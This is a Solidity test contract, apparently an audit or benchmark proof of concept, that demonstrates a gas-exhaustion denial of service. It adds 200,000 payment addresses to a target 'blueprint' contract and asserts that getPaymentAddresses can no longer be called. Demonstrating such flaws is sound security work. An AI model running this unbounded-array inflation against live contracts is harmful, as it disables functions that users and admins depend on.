// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L10_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user = vm.addr(0xB0B);
        address attacker = address(this);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(blueprint.getPaymentAddresses.selector);

        vm.prank(user);
        bool okBefore = _probe("listPaymentAddresses", address(blueprint), data);
        assertTrue(okBefore, "probe before failed");

        _inflate(200_000);

        vm.prank(user);
        bool okAfter = _probe("listPaymentAddresses", address(blueprint), data);
        assertFalse(okAfter, "getPaymentAddresses still callable after inflation");
    }

    function _inflate(uint256 n) private {
        for (uint256 i = 0; i < n; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + i)));
        }
    }
}
